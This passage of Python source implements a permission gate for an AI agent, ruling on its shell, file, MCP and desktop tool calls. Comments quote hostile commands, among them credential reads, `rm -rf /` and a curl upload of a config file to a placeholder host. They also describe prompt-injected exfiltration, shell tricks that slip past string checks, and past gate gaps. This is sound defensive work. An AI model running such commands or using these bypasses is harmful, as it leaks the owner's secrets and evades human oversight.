        self._approve_targets: dict[str, dict[str, str | None]] = {}

        # Compile blocked patterns once
        self._blocked_re = [re.compile(p) for p in _ALWAYS_BLOCKED_PATTERNS]
        self._approve_re = [re.compile(p) for p in _APPROVE_BASH_PATTERNS]
        # Trusted allowlist = built-in patterns + any from config.allowed_commands
        self._trusted_re = [
            re.compile(p)
            for p in (_TRUSTED_COMMAND_PATTERNS + list(allowed_commands or []))
        ]

    # ------------------------------------------------------------------
    # Factory
    # ------------------------------------------------------------------

    @classmethod
    def from_config(cls, config_path: str | Path | None = None) -> SecurityGate:
        """Load SecurityGate from prometheus.yaml security section.

        ⚠ Pass *config_path*. Omitting it falls back to the module-level
        default, and a gate built from a config that could not be read keeps
        the hardcoded ``denied_paths`` floor but loses every CONFIG-supplied
        ``denied_commands`` entry — measured, ``cat /etc/shadow`` goes
        DENY -> ALLOW. The read is now loud about that (see
        prometheus.config.load) instead of substituting ``{}`` in silence, but
        loud is a diagnosis, not a fix: the caller still ends up with a gate
        that is missing its deny list.
        """
        explicit = config_path is not None
        if config_path is None:
            from prometheus.config.defaults import resolve_config_path
            config_path = resolve_config_path()

        load = load_config_file(
            config_path,
            subsystem="security_gate",
            substituting="the shipped denied_paths floor with NO configured "
                         "denied_commands, allowed_commands or workspace roots",
            explicit=explicit,
        )
        sec = load.section("security")

        # Sprint 11: optionally create audit logger + exfiltration detector
        audit_logger = None
        exfil_detector = None
        audit_cfg = sec.get("audit", {})
        if audit_cfg.get("enabled", True):
            from prometheus.config.paths import get_data_dir
            audit_logger = AuditLogger.open_for_this_process(get_data_dir() / "security")

        exfil_cfg = sec.get("exfiltration", {})
        if exfil_cfg.get("enabled", True):
            exfil_detector = ExfiltrationDetector()

        return cls(
            denied_commands=sec.get("denied_commands") or [],
            denied_paths=resolve_denied_paths(sec),
            allowed_commands=sec.get("allowed_commands") or [],
            workspace_root=resolve_workspace_root(sec),
            config_path=config_path,
            mode=sec.get("permission_mode", "default"),
            audit_logger=audit_logger,
            exfiltration_detector=exfil_detector,
            grants=load_configured_grants(sec),
            always_ask_tools=sec.get("always_ask_tools") or [],
        )

    # ------------------------------------------------------------------
    # Audit helper
    # ------------------------------------------------------------------

    def _audit_log(
        self,
        tool_name: str,
        decision: AuditDecision,
        reason: str,
        tool_input: dict | str | None = None,
        *,
        safety: bool = False,
    ) -> None:
        """Write to audit log if an AuditLogger is attached. ``safety`` marks the row as a safety check's."""
        if self._audit is None:
            return
        trust_val = self._mode_trust_level()
        kw: dict[str, Any] = {"safety": True} if safety else {}
        self._audit.log(
            tool_name=tool_name,
            decision=decision,
            trust_level=trust_val,
            reason=reason,
            tool_input=tool_input,
            **kw,
        )

    # ------------------------------------------------------------------
    # Runtime mode toggle (Telegram /gate)
    # ------------------------------------------------------------------

    def set_mode(self, mode: str | PermissionMode) -> PermissionMode:
        """Change the permission mode at runtime without a restart.

        Accepts a PermissionMode or its string name ("default", "strict",
        "autonomous"). The new mode applies to every subsequent evaluate()
        call. In-memory only: a daemon restart restores the mode from
        config (security.permission_mode), so the gate always comes back
        ON in its configured posture.
        """
        self._mode = (
            mode if isinstance(mode, PermissionMode) else PermissionMode(mode)
        )
        return self._mode

    def current_mode(self) -> PermissionMode:
        return self._mode

    def configured_mode(self) -> PermissionMode:
        """The mode the gate was built with (security.permission_mode), whatever ``set_mode`` did since."""
        return self._configured_mode

    def _mode_trust_level(self) -> int:
        if self._mode == PermissionMode.AUTONOMOUS:
            return TrustLevel.AUTONOMOUS
        if self._mode in (PermissionMode.STRICT, PermissionMode.CAUTIOUS):
            return TrustLevel.APPROVE
        return TrustLevel.AUTO

    # ------------------------------------------------------------------
    # Public interface — used by agent_loop.py permission_checker slot
    # ------------------------------------------------------------------

    def evaluate(
        self,
        tool_name: str,
        *,
        is_read_only: bool = False,
        file_path: str | None = None,
        command: str | None = None,
        origin: str = ORIGIN_SYSTEM,
        workspace_roots: "tuple[Path, ...] | list[Path] | None" = None,
        path_is_write: bool | None = None,
        computer_action: ComputerExtent | None = None,
        computer_unknown: str | None = None,
        tool_targets: "tuple[str, ...] | list[str] | None" = None,
        tool_args_digest: str | None = None,
    ) -> PermissionDecision:
        """Evaluate whether a tool call is permitted.

        ``path_is_write`` says whether ``file_path`` is a path this call WRITES
        to, as declared by the tool's own parameter schema
        (``permissions.tool_paths.gate_path_is_write``). It is what the
        workspace boundary keys on. ``None`` means the caller did not say, and
        the boundary falls back to ``not is_read_only`` — the per-call property
        the gate already has. It never falls back to a list of tool names; that
        list is what let four writing tools cross the boundary unprompted.

        ``workspace_roots`` (item W, 2026-09-01): the write boundary for THIS
        call, when the calling session has a workspace of its own. None keeps
        the gate's configured roots. The gate follows the session: a
        conversation pointed at a repo has that repo as its write boundary,
        so this is per-call state, never stored on the gate.

        Called by agent_loop._execute_tool_call() with keyword args.

        ``origin``:
          ``"user"``    — request comes from a present human (Telegram, CLI,
                          Web). Bash commands skip the network/install
                          approve-patterns; an ExfiltrationDetector match asks
                          (refused in AUTONOMOUS) instead of being refused. Always-blocked
                          patterns and denied_commands STILL refuse; the
                          write_file workspace gate still applies, as an
                          approval prompt rather than a refusal.
          ``"system"``  — automated/background (SENTINEL, GEPA, AutoDream,
                          smoke-tests, cron, SYMBIOTE phases). Full
                          restrictions apply. This is the safer default.

        ``denied_paths`` — including the ``_ALWAYS_DENIED_PATHS`` floor — is
        NOT in that list, and this docstring claimed for a long time that it
        was. It is checked only when a ``file_path`` argument is passed:
        ``_check_denied_path`` below is nested under ``if file_path:``. So it
        covers the path-declaring tools and does NOT cover bash, at EITHER
        origin — the gate is handed a command string and never sees the paths
        inside it. Verified by outcome, not inferred: at ``origin="user"``
        ``rm -rf /`` and a denied_command both DENY, while
        ``cat /home/<user>/.gnupg/x`` and ``echo x > /home/<user>/.ssh/x`` both
        ALLOW.

        This is not an origin distinction and tightening ``origin`` does not
        fix it. Enforcing the floor for bash needs a control below the tool
        layer, because any check on the command string is defeated by
        ordinary shell — ``cd ~/.ssh && cat id_*``, ``$HOME`` indirection,
        globs, ``sh -c``.
        """
        is_user = (origin == ORIGIN_USER)
        # A DESKTOP ACTION is recognised by its schema (the caller passes the
        # extent it assembled, or the reason it could not), never by its name.
        is_computer = computer_action is not None or bool(computer_unknown)

        # Exfiltration check: a network command that names a sensitive file (a key, a credentials file,
        # Prometheus's own config). At system origin it is refused, as since Sprint 11. At user origin it used
        # to be skipped ("a present human is responsible for what they ask the agent to send"), but an owner
        # turn is not only the owner's words: after a tool result the model may be choosing the command for
        # whoever wrote that result, and `curl --data-binary @<config> <host>` then ran with no prompt. So an
        # owner turn now ASKS, every time, before a remembered grant can cover it, and refuses in AUTONOMOUS
        # (the mode asks nothing, and this is not an approval tier it may waive). Approval rather than refusal
        # in an owner turn because the detector's patterns also match legitimate owner work (an mTLS client
        # key, copying a deploy key the owner asked to copy).
        if self._exfil and tool_name == "bash" and command:
            exfil_match = self._exfil.check_command(command)
            if exfil_match and (not is_user or self._mode == PermissionMode.AUTONOMOUS):
                reason = f"Exfiltration blocked: {exfil_match.reason}"
                self._audit_log(tool_name, AuditDecision.DENY, reason, command, safety=True)
                return PermissionDecision.deny(reason, safety=True)
            if exfil_match:
                # The floor first: an always-blocked pattern or a denied_commands entry in the same line is refused,
                # as it would be without the upload (appending an upload must never make a refused command askable).
                floor = self._check_blocked_command(command)
                if floor:
                    self._audit_log(tool_name, AuditDecision.DENY, floor, command, safety=_is_safety_floor(floor))
                    return PermissionDecision.deny(floor, safety=_is_safety_floor(floor))
                from prometheus.permissions.audit import AuditLogger
                from prometheus.permissions.exfiltration import (
                    SENSITIVE_UPLOAD_PREFIX,
                    came_from_content,
                    destination_hosts,
                    reroutes,
                    unread_destination,
                )

                hosts = destination_hosts(command)
                if not hosts:
                    where = "not recognised from the command line"
                elif len(hosts) == 1:
                    where = hosts[0]
                else:
                    where = "several: " + ", ".join(hosts) + " (the command names more than one; read it)"
                if unread_destination(command):
                    where += ("; the command also gives curl or wget a destination that cannot be read as a host "
                              "here, so read the command")
                if reroutes(command):
                    where += "; the command reroutes the connection (--resolve, --connect-to or a proxy), so the "
                    where += "real address may differ"
                # repr, as every other reason in the gate: a newline, an escape or a direction mark in the command
                # cannot make a line of its own in the prompt. Secrets in the line are masked as in the argument view.
                shown = AuditLogger.redact_for_consent(command)
                reason = (f"{SENSITIVE_UPLOAD_PREFIX} ({exfil_match.reason}).\n"
                          f"Command: {shown!r}\n"
                          f"Destination: {where}")
                if came_from_content(command, hosts):
                    reason += ("\nWARNING: this request matches content the agent read (a tool result or a message "
                               "that is not yours), not something you asked for. Approve only if you meant to send "
                               "this file there.")
                self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, command, safety=True)
                # No command in the target: derive_grant then has no extent and mints nothing, so the prompt offers
                # no lasting scope. A grant could never cover this check (it runs before grants), and offering
                # /remember for it would be consent under a false description.
                self._remember_approve_target(reason, file_path=None, command=None)
                return PermissionDecision.approve(reason, safety=True)

        # AUTONOMOUS mode: suppress the APPROVAL tiers — never the FLOOR.
        #
        # This branch returns before the denied-path check below, so until now
        # `/gate off` allowed write_file and read_file on ~/.ssh, ~/.gnupg and
        # the daemon env file, while its own reply text told the operator that
        # "denied paths still enforced". Measured, not inferred: at mode
        # autonomous, write_file and read_file on ~/.ssh/id_rsa both returned
        # ALLOW where default and strict both returned DENY.
        #
        # The floor is not a mode. What autonomous drops is the APPROVE tier
        # (workspace prompts, strict confirmations) and configured policy —
        # deliberately still `_is_always_blocked` here, not
        # `_check_blocked_command`, so denied_commands stays a policy the mode
        # can waive while the always-blocked patterns cannot be.
        #
        # ⚠ AND IT DOES NOT WAIVE DESKTOP CONSENT (computer-use v1.1, D1).
        # This branch used to return ALLOW before the computer rule below was
        # reached, so under `/gate off` a known extent and an unknown one were
        # both allowed — clicks AND typed text, unprompted, with the payload
        # rule never consulted. A computer action's consent is not a mode: it
        # falls through to the same grants check and the same computer rule
        # as in DEFAULT, so `/gate off` neither waives nor tightens it.
        # Ordinary tools are untouched — tests/test_gate_computer_floor.py
        # holds them to a golden table captured before this line existed.
        # TRUSTED STATE and PROJECT INSTRUCTION FILES. A write to Prometheus's own config, identity files, memory
        # or skills — or to a project instruction file the assembler loads (PROMETHEUS.md, CLAUDE.md, AGENTS.md and
        # the rest, from the session's workspace upward, into the next run's system prompt, so a write to one is a
        # write to the agent's own future instructions) — asks the owner, whatever the mode, the workspace or a
        # remembered grant says. Before the AUTONOMOUS return and before grants, for that reason; after ONE floor
        # check, so a denied path (the config file) is still refused outright.
        writes = path_is_write if path_is_write is not None else not is_read_only
        # Bot owner-state isolation (WP-X.48 / B-2, B-3): in a bot run, deny
        # path-based reads/writes under owner state (all of ~/.prometheus,
        # config/data/node/pairing dirs, vault, main wiki/memory), EXCEPT the
        # bot's own workspace. read_main internal bots may read non-secret owner
        # state; no bot ever writes it. Runs BEFORE _trusted_paths APPROVE,
        # BEFORE AUTONOMOUS, and BEFORE remembered grants so bots always receive
        # DENY rather than APPROVE or ALLOW.
        if file_path:
            bot_reason = bot_owner_state_denial(file_path, writes=writes)
            if bot_reason:
                self._audit_log(tool_name, AuditDecision.DENY, bot_reason, file_path)
                return PermissionDecision.deny(bot_reason)
        if file_path and writes:
            from prometheus.context.prometheusmd import is_instruction_file

            reason = self._check_denied_path(file_path)
            if reason:
                self._audit_log(tool_name, AuditDecision.DENY, reason, file_path)
                return PermissionDecision.deny(reason)
            launch = denying_entry(str(Path(file_path).expanduser().resolve()), self._write_denied_paths)
            if launch is not None:
                reason = (f"{file_path} is Prometheus's launch configuration ({launch!r}): only the daemon writes it")
                self._audit_log(tool_name, AuditDecision.DENY, reason, file_path)
                return PermissionDecision.deny(reason)
            startup = denying_entry(str(Path(file_path).expanduser().resolve()), self._startup_paths)
            if startup is not None:
                reason = (f"{file_path} is part of what starts Prometheus ({startup!r}): its service files and its "
                          f"install are written by its installers, never by an agent tool")
                self._audit_log(tool_name, AuditDecision.DENY, reason, file_path)
                return PermissionDecision.deny(reason)
            session = denying_entry(str(Path(file_path).expanduser().resolve()), self._session_start_paths)
            if session is not None:
                reason = (f"{file_path} runs, or is read, as you when you log in, open a shell or run git "
                          f"({session!r}), outside every Prometheus floor: you edit it yourself, never an agent tool")
                self._audit_log(tool_name, AuditDecision.DENY, reason, file_path)
                return PermissionDecision.deny(reason)
            trusted = denying_entry(str(Path(file_path).expanduser().resolve()), self._trusted_paths)
            if trusted is not None:
                reason = (f"{file_path} is Prometheus's trusted state (its config, identity files, memory, skills "
                          f"or agent profiles): a write there needs the owner's approval")
                self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, file_path)
                return PermissionDecision.approve(reason)
            if is_instruction_file(Path(file_path).expanduser()):
                reason = (f"{file_path} is a project instruction file, loaded into the agent's prompt on its next "
                          f"run: a write there needs the owner's approval")
                self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, file_path)
                return PermissionDecision.approve(reason)

        if self._mode == PermissionMode.AUTONOMOUS and not is_computer:
            if command and self._is_always_blocked(command):
                reason = f"Blocked command pattern: {command!r}"
                self._audit_log(tool_name, AuditDecision.DENY, reason, command, safety=True)
                return PermissionDecision.deny(reason, safety=True)
            if file_path:
                reason = self._check_denied_path(file_path)
                if reason:
                    self._audit_log(tool_name, AuditDecision.DENY, reason, file_path)
                    return PermissionDecision.deny(reason)
            from prometheus.permissions.always_ask import always_ask_match as _always_ask_match

            aa_reason = _always_ask_match(
                tool_name,
                is_read_only=is_read_only,
                extra_patterns=self._always_ask_tools,
                trust_read_only=False,
            )
            if aa_reason is not None:
                reason = f"Always-ask action requires per-call owner approval ({aa_reason}): {tool_name}"
                self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, command or file_path)
                self._remember_approve_target(
                    reason, file_path=file_path, command=command, always_ask=True,
                )
                return PermissionDecision.approve(reason)
            self._audit_log(tool_name, AuditDecision.ALLOW, "Auto-allowed (autonomous)")
            return PermissionDecision.allow(level=TrustLevel.AUTONOMOUS)

        # --- LEVEL 0: check always-blocked patterns (both origins) ---
        if command:
            reason = self._check_blocked_command(command)
            if reason:
                self._audit_log(tool_name, AuditDecision.DENY, reason, command, safety=_is_safety_floor(reason))
                return PermissionDecision.deny(reason, safety=_is_safety_floor(reason))

        # --- Check denied_paths (both origins) ---
        if file_path:
            reason = self._check_denied_path(file_path)
            if reason:
                self._audit_log(tool_name, AuditDecision.DENY, reason, file_path)
                return PermissionDecision.deny(reason)

        # --- Non-grantable always-ask floor (Phase 2) → APPROVE, never silenced by grants ---
        # Financial/payment/checkout/outbound-telephony actions and owner-listed
        # `security.always_ask_tools` always require fresh per-call human consent.
        from prometheus.permissions.always_ask import always_ask_match as _always_ask_match

        always_ask_reason = _always_ask_match(
            tool_name,
            is_read_only=is_read_only,
            extra_patterns=self._always_ask_tools,
            trust_read_only=True,
        )
        if always_ask_reason is not None:
            reason = f"Always-ask action requires per-call owner approval ({always_ask_reason}): {tool_name}"
            self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, command or file_path)
            self._remember_approve_target(
                reason, file_path=file_path, command=command, always_ask=True,
            )
            return PermissionDecision.approve(reason)

        # --- Approval grants (both origins) → ALLOW ---
        # Remembered approvals. Same position as the trusted allowlist: after
        # every DENY-tier check, before the APPROVE tier — a grant can silence
        # a prompt, never resurrect a block.
        #
        # Per-bot isolation (WP-X.48 / B-1): a bot run ONLY matches grants
        # scoped to that exact bot_id (never unscoped daemon grants, never
        # another bot's grants), and an owner run (current_bot is None) ONLY
        # matches unscoped grants (never a bot's grants).
        if self._grants:
            from prometheus.engine.tool_context import (
                active_bot_id as _active_bot_id,
                is_bot_run_context as _is_bot_run_context,
                is_unattended_run as _is_unattended_run,
            )

            current_bot = _active_bot_id()
            current_unattended = _is_unattended_run()
            # Fail closed: a malformed ``bot:`` session id never falls back to unscoped owner grants.
            grant_lookup_allowed = not (_is_bot_run_context() and current_bot is None)
            # ⚠ ONLY AN EXACT `computer_action` GRANT MAY SILENCE A DESKTOP
            # ACTION (D18). A legacy `tool` grant naming a computer tool —
            # `security.grants` still loads `kind: tool` rows — matched EVERY
            # call of it by name: any app, and even an extent this gate could
            # not assemble. For an ordinary tool nothing changes.
            #
            # Run-mode scoping: scheduled and other unattended runs honor ONLY
            # grants explicitly marked ``run_mode == "unattended"``. Grants
            # created in attended chats never apply to unattended runs.
            matched = next(
                (g for g in self._grants
                 if grant_lookup_allowed
                 and g.bot_id == current_bot
                 and (not current_unattended or g.run_mode == GRANT_RUN_MODE_UNATTENDED)
                 and g.kind != TOOL_TARGET_KIND
                 and (not is_computer or g.kind == COMPUTER_ACTION_KIND)
                 and g.matches(tool_name, file_path, command,
                               computer_action.value if computer_action else None)),
                None,
            )
            if (grant_lookup_allowed and matched is None and not is_computer and is_user and tool_targets
                    and tool_args_digest and tool_name not in self._owner_critical_tools()):
                # Every target the call names must be covered, each by a grant for this exact tool and target with
                # the same other arguments. Only on the owner's own turn: a system-origin run (a subagent, an
                # unattended turn) is asked, as before these grants. A tool on the owner's critical list is never
                # waved through by one, whatever was remembered before the list named it.
                targets = [str(t) for t in tool_targets if str(t)]
                covering = [
                    next((g for g in self._grants
                          if g.bot_id == current_bot
                          and (not current_unattended or g.run_mode == GRANT_RUN_MODE_UNATTENDED)
                          and g.kind == TOOL_TARGET_KIND
                          and g.matches(tool_name, None, None, tool_target=t, tool_args_digest=tool_args_digest)),
                         None)
                    for t in targets
                ]
                if targets and all(g is not None for g in covering):
                    matched = covering[0]
            if matched is not None:
                self._audit_log(
                    tool_name, AuditDecision.ALLOW,
                    f"Auto-allowed (approval grant: {matched.kind} "
                    f"{matched.value or matched.tool_name}, {matched.scope})",
                    command or file_path,
                )
                return PermissionDecision.allow(level=TrustLevel.AUTO)

        # --- LEVEL 1: third-party MCP tools (FOUNDATION 2.3a) → APPROVE,
        # every call. Both origins: a present human asked for the TASK, not
        # for whatever a third-party server does with it. Placed after
        # grants, so a `security.grants` entry of kind "tool" silences the
        # prompt for exactly that tool; AUTONOMOUS mode returned above and
        # waives this tier like every other APPROVE.
        #
        # ⚠ WHAT THIS DOES NOT DO. `/approve always` on an MCP request
        # approves ONCE and remembers NOTHING. The request carries no path
        # and no command, so derive_grant (approval_queue.py, rule 4) has
        # no extent to describe and mints no grant — the reply says so.
        # This comment claimed the opposite from #315 until 2026-09-18. The
        # unit of remembered consent for an MCP tool is undecided design
        # work, not a missing line; do not "fix" it here by minting the
        # widest grant in the system from the least information.
        #
        # THE SERVER'S readOnlyHint IS NOT TRUSTED TO SKIP THE PROMPT (ruled
        # 2026-09-18). It is a third party's self-declaration with no check
        # beneath it: the adapter's input model declares no fields, so the
        # gate never sees an MCP argument — denied_paths, the workspace
        # boundary and the exfiltration detector all key off values that
        # are None on this path. For a builtin, "read-only" is backed by
        # the floor (read_file on ~/.ssh is DENIED before this tier); for an
        # MCP tool it is backed by nothing, and a "read-only" tool that
        # returns ~/.ssh/id_rsa into model context is exactly what the floor
        # exists to stop. Honouring the hint was the trust-the-success-
        # message shape, at the security boundary. The hint is still
        # recorded (McpCatalogTool.read_only_hint, the REST card) and named
        # in the reason so the operator sees what the server claimed.
        #
        # Before #315, every MCP call fell through to auto-allow: the
        # adapter hardcoded is_read_only=True, declared no path params the
        # gate could see, and carried no command — three misses that
        # composed to "the sanctioned third-party surface is the ungated one".
        # --- LEVEL 1: a COMPUTER-USE action → APPROVE (both origins) ---
        #
        # ⚠ THIS RULE IS WHY THE WRAPPED TOOLSET IS NOT A REGRESSION. Measured
        # on origin/main BEFORE it existed, with the real gate:
        #
        #     mcp__cua__click     -> PROMPT   (the mcp__ prefix rule below)
        #     computer_click      -> ALLOW    reason ''
        #     computer_type_text  -> ALLOW
        #     computer_kill_app   -> ALLOW
        #
        # A click carries no file_path and no command, so every tier below is
        # skipped and `evaluate` falls through to "Auto-allowed" at the tail.
        # The ONLY thing holding a third-party desktop action in front of a
        # human was the `mcp__` NAME PREFIX — and wrapping a driver as a
        # first-party toolset, the change that lets the gate read arguments at
        # all, deletes that prefix. The protection lived in the name, and the
        # refactor credited with improving it would have removed it.
        #
        # So: a computer action is recognised by its SCHEMA (the tool declares
        # `x-prometheus-computer-verb`), never by its name, and it lands here
        # rather than in the tail. Placed after the grants check above, so a
        # remembered `computer_action` grant still silences the prompt, and
        # after every DENY tier, so it can never resurrect a block.
        if computer_unknown:
            # Declared a verb, extent could not be assembled. UNKNOWN PROMPTS —
            # it must never read as "not a computer action" and fall through.
            self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, computer_unknown)
            self._remember_approve_target(computer_unknown, file_path=None, command=None)
            return PermissionDecision.approve(computer_unknown)
        if computer_action is not None:
            reason = (
                f"{tool_name} acts on the desktop: "
                f"{computer_action.describe()}"
            )
            if not computer_action.rememberable:
                # Named in the reason so the operator is told WHY no lasting
                # grant is on offer, rather than silently not being offered one.
                reason = f"{reason} — {computer_action.why_not_rememberable()}"
            self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason)
            self._remember_approve_target(
                reason, file_path=file_path, command=command,
                computer_action=computer_action,
            )
            return PermissionDecision.approve(reason)

        if tool_name.startswith("mcp__"):
            claim = (
                "the server declares it read-only; the hint is not trusted "
                "to skip confirmation" if is_read_only
                else "not declared read-only by its server"
            )
            reason = (
                f"Third-party MCP tool {tool_name} requires confirmation "
                f"({claim})"
            )
            self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason)
            self._remember_approve_target(
                reason, file_path=file_path, command=command, is_read_only=is_read_only,
            )
            return PermissionDecision.approve(reason)

        # --- LEVEL 1: a WRITE outside the workspace → APPROVE
        # (both origins — this is the path-traversal guarantee) ---
        # `file_path` first, and it is load-bearing. The old predicate was
        # `tool_name in {"write_file","edit_file"}`, which excluded bash by
        # construction; the new one is "this call writes", which does NOT —
        # bash is not read-only either. Requiring a resolved path keeps the
        # boundary about FILE writes, where it has always been, instead of
        # silently pulling every command into strict-mode confirmation.
        # (Dropping this cost 23 test failures across cron, denied-paths and
        # the grant-floor invariant before it was put back.)
        if file_path and self._write_boundary_applies(is_read_only, path_is_write):
            if self._mode in (PermissionMode.STRICT, PermissionMode.CAUTIOUS):
                reason = f"{tool_name} requires confirmation in {self._mode.value} mode"
                self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason)
                self._remember_approve_target(reason, file_path=file_path, command=command)
                return PermissionDecision.approve(reason)
            if not self._within_workspace(file_path, roots=workspace_roots):
                reason = f"{tool_name} targets path outside workspace: {file_path}"
                self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason)
                self._remember_approve_target(reason, file_path=file_path, command=command)
                return PermissionDecision.approve(reason)

        # --- Trusted command allowlist (both origins) → ALLOW ---
        # Lets a vetted command (e.g. an HF .gguf model download to the GPU box)
        # run as a SYSTEM-trust background task without a human approver. Placed
        # AFTER always-blocked / denied / exfiltration, so it can never bypass
        # them; the pattern is narrow and command-chaining is rejected.
        if tool_name == "bash" and command and self._is_trusted_command(command):
            self._audit_log(
                tool_name, AuditDecision.ALLOW,
                "Auto-allowed (trusted command pattern)", command,
            )
            return PermissionDecision.allow(level=TrustLevel.AUTO)

        # --- LEVEL 1: cautious — EVERY shell command the model runs → APPROVE, in BOTH origins. In a turn the
        # owner started, the owner asked for the turn; the model wrote the command. This used to skip user origin,
        # so a write the gate held for approval could go through the shell unasked instead. New app installs start
        # here: on macOS the daemon has no shell floor, so the prompt is the protection. A remembered grant (checked
        # earlier) and the operator's trusted-command allowlist (just above) still apply.
        if tool_name == "bash" and self._mode == PermissionMode.CAUTIOUS:
            reason = f"Shell commands require confirmation in cautious mode: {command!r}"
            self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, command)
            self._remember_approve_target(reason, file_path=None, command=command)
            return PermissionDecision.approve(reason)

        # --- LEVEL 1: bash with network/install commands → APPROVE
        # (system origin only — user-initiated curl/pip/wget/ssh allowed) ---
        if tool_name == "bash" and command and not is_user:
            if self._is_approve_pattern(command):
                if self._mode != PermissionMode.AUTONOMOUS:
                    reason = f"Command requires approval: {command!r}"
                    self._audit_log(tool_name, AuditDecision.CONFIRM_PENDING, reason, command, safety=True)
                    self._remember_approve_target(reason, file_path=None, command=command)
                    return PermissionDecision.approve(reason, safety=True)

        # --- LEVEL 2 / 3: allow ---
        level = TrustLevel.AUTO if not is_read_only else TrustLevel.AUTO
        reason = "Auto-allowed (user-initiated)" if is_user else "Auto-allowed"
        self._audit_log(tool_name, AuditDecision.ALLOW, reason)
        return PermissionDecision.allow(level=level)

    # ------------------------------------------------------------------
    # Acceptance-test interface (pre_tool_use convention)
    # ------------------------------------------------------------------

    def pre_tool_use(
        self,
        tool_name: str,
        tool_input: dict[str, Any],
        context: dict[str, Any],
    ) -> PermissionDecision:
        """Evaluate a tool call from a raw tool_input dict.

        ``context`` may carry ``"origin"`` (``"user"`` or ``"system"``) or
        ``"session_id"`` from which an origin is derived. Defaults to
        ``"system"`` for backward compatibility with callers that only pass
        the bare two-arg shape (existing acceptance test).

        Compatible with sprint acceptance test:
            result = gate.pre_tool_use('bash', {'command': 'rm -rf /'}, {})
            assert result.action == 'DENY'
        """
        # NOTE: this key list is the acceptance-test entry point, NOT the
        # production path. Real dispatch resolves the target through
        # permissions/tool_paths.gate_path_for, which reads each tool's own
        # schema — `destination`, `output_path` and `save_to` are all invisible
        # to the three names below. Kept for the documented two-arg test shape;
        # do not grow it into a second enumeration.
        command = tool_input.get("command") or tool_input.get("cmd")
        file_path = (
            tool_input.get("path")
            or tool_input.get("file_path")
            or tool_input.get("filepath")
        )
        origin = context.get("origin") if isinstance(context, dict) else None
        if not origin:
            origin = origin_from_session_id(
                context.get("session_id") if isinstance(context, dict) else None
            )
        return self.evaluate(
            tool_name,
            is_read_only=False,
            file_path=str(file_path) if file_path else None,
            command=str(command) if command else None,
            origin=origin,
        )

    # ------------------------------------------------------------------
    # Internal helpers
    # ------------------------------------------------------------------

    # ------------------------------------------------------------------
    # The write boundary
    # ------------------------------------------------------------------

    @staticmethod
    def _write_boundary_applies(
        is_read_only: bool, path_is_write: bool | None
    ) -> bool:
        """Does the workspace boundary govern this call?

        A PROPERTY OF THE WRITE, NOT A LIST OF TOOL NAMES. The predicate used
        to be ``tool_name in {"write_file", "edit_file"}``, and four tools that
        write to arbitrary caller-supplied paths were not named in it.

        The answer comes from ``path_is_write`` — the tool's own PARAMETER
        declaration, threaded in by the caller
        (``permissions.tool_paths.gate_path_is_write``). That is the finest
        unit available, and the only one that gets these right:

            video_generate.image_path   the SOURCE image it reads
            task_create.watch_dir       a directory a file_watch task watches
            cron's file_path=cwd        a working directory, not a target

        all of which are paths passed to the gate by callers that are NOT
        read-only. Keying on the tool, or on ``not is_read_only``, prompts for
        every one of them — measured: 23 test failures across cron,
        denied-paths and the grant-floor invariant.

        A PATH ON THE CALL SAYS ONLY THAT A PATH IS INVOLVED. cron hands this
        gate the job's working directory so ``denied_paths`` can rule on where
        the job runs; the denied-path tests hand it a read target. Neither is
        a write, neither call is read-only, and nothing at runtime can tell
        them apart from a real write without guessing — which is what every
        previous failure in this subsystem did.

        WHY AN UNDECLARED CALLER DOES NOT TRIP THE BOUNDARY, AND WHY THAT IS
        NOT FAIL-OPEN. ``None`` means the caller passed a path without saying
        whether it is written. At RUNTIME that cannot be resolved without
        guessing, and guessing is what this whole area keeps getting wrong. So
        it is resolved at BUILD time instead:
        ``test_write_boundary_is_a_property`` fails if any call site in
        ``src/`` passes ``file_path=`` without either declaring
        ``path_is_write=`` or being registered with a reason. An undeclared
        write is a broken build, not a silent pass — which is the fail-closed
        property, moved to where it can actually be enforced.

        ``is_read_only`` is accepted for signature symmetry and deliberately
        unused; reading it here is what produced the over-refusals above.
        """
        del is_read_only
        return bool(path_is_write)

    # ------------------------------------------------------------------
    # Approval grants
    # ------------------------------------------------------------------

    def _remember_approve_target(
        self, reason: str, file_path: str | None, command: str | None,
        computer_action: ComputerExtent | None = None,
        *,
        is_read_only: bool = False,
        always_ask: bool = False,
    ) -> None:
        """Keep the structured target behind an APPROVE reason so the
        approval queue can derive a Grant without parsing free text."""
        self._approve_targets[reason] = {
            "file_path": file_path,
            "command": command,
            "computer_action": computer_action,
            "is_read_only": is_read_only,
            "always_ask": always_ask,
        }
        if len(self._approve_targets) > 128:  # bounded; oldest entries drop
            for key in list(self._approve_targets)[:32]:
                self._approve_targets.pop(key, None)

    def approve_target_for(self, reason: str) -> dict[str, Any]:
        return self._approve_targets.get(
            reason,
            {"file_path": None, "command": None, "computer_action": None},
        )

    def add_grant(self, grant: Grant) -> Grant:
        """Register a grant. Returns the EFFECTIVE grant (new or upgraded).

        ⚠ SPRINT-CONSENT — the dedupe used to ignore ``scope``, and that made
        memory and disk disagree. ``/approve always`` on a target already
        covered by an ``until_restart`` grant hit this early ``return``, so
        the in-memory entry kept ``scope="until_restart"`` while
        ``persist_grant`` — a separate call in ``cmd_approve`` — still wrote
        the entry to the config file. Two stores of one truth, inside the
        permission system. Harmless only because ``matches()`` never reads
        scope; a revoke that consulted one view would have missed the other.

        Now: same identity (kind, value, tool) UPGRADES in place rather than
        being dropped. The original ``grant_id`` is kept deliberately — the
        operator may already have been shown it, and revocation names it.
        """
        for existing in self._grants:
            if (existing.kind, existing.value, existing.tool_name, existing.bot_id) == (
                grant.kind, grant.value, grant.tool_name, grant.bot_id
            ):
                if existing.scope != "persistent" and grant.scope == "persistent":
                    # THE ONE PERMITTED MUTATION of scope after
                    # construction, and it is a state TRANSITION rather
                    # than a caller filling in a field derive_grant left
                    # blank: an existing until-restart grant is being
                    # upgraded because the operator has now said
                    # "always". test_no_caller_patches_scope_or_widened
                    # asserts this is the only one.
                    existing.scope = "persistent"
